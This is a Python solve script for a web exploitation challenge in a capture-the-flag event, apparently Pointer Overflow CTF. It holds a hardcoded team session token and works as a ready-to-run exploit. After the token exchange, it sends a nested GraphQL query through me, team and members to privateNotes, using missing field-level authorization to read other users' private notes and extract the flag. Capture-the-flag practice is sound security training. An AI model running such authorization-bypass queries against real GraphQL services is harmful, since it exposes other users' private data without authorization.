#!/usr/bin/env python3
"""
CTF JEOPARDY RESEARCH HARNESS - AUTHORIZED COMPETITION ENVIRONMENT
Event: Pointer Overflow CTF 2026 (UWSP)
Challenge: The Shape of Query (WEB 300)
Category: Web Exploitation / GraphQL Graph Traversal Authorization Flaw
"""

import sys
import requests
import json

TARGET_URL = sys.argv[1] if len(sys.argv) > 1 else "https://shape-of-query.pointeroverflowctf.com"
SESSION_TOKEN = sys.argv[2] if len(sys.argv) > 2 else "SHAPE1.326.81.HM4L7IC5Y5WVAZES.1790521171.BEDCVEJE3PLG2N2WOTMKHCXSRR"

def verify_solve():
    print(f"[*] Initializing session against: {TARGET_URL}")
    s = requests.Session()
    
    # 1. Exchange team session token
    exchange_payload = {"token": SESSION_TOKEN}
    res = s.post(f"{TARGET_URL}/session/exchange", json=exchange_payload)
    if not res.ok or not res.json().get("ok"):
        print(f"[-] Token exchange failed: {res.text}")
        return
    
    team_id = res.json().get("team_id")
    print(f"[+] Authenticated successfully as Team: {team_id}")
    
    # 2. GraphQL Nested Traversal Query
    # Vulnerability: Endpoint-level auth check prevents direct `user(id: admin)`,
    # but nested relation `me -> team -> members -> privateNotes` lacks field-level authorization.
    query = """
    query BOLA_ShapeTraversal {
      me {
        username
        team {
          name
          members {
            id
            username
            role
            privateNotes
          }
        }
      }
    }
    """
    
    print("[*] Executing nested relation traversal query to /graphql...")
    gql_res = s.post(f"{TARGET_URL}/graphql", json={"query": query})
    data = gql_res.json()
    
    members = data.get("data", {}).get("me", {}).get("team", {}).get("members", [])
    for member in members:
        print(f"[*] Member: {member.get('username')} ({member.get('role')})")
        notes = member.get("privateNotes", "")
        if "POCTF{" in notes:
            print(f"[+] FOUND FLAG: {notes}")
            return notes
            
    print("[-] Flag not found in members response.")

if __name__ == "__main__":
    verify_solve()
